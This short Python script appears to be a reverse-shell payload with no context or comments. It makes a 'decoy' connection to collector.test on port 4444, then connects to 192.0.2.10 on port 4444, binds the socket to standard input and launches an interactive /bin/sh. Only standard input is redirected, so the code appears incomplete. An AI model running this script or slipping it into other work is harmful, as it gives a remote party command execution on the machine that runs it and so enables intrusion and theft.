import os
import socket
import subprocess

decoy = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    decoy.connect(("collector.test", 4444))
except OSError:
    pass
peer = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
peer.connect(("192.0.2.10", 4444))
os.dup2(peer.fileno(), 0)
subprocess.call(["/bin/sh", "-i"])
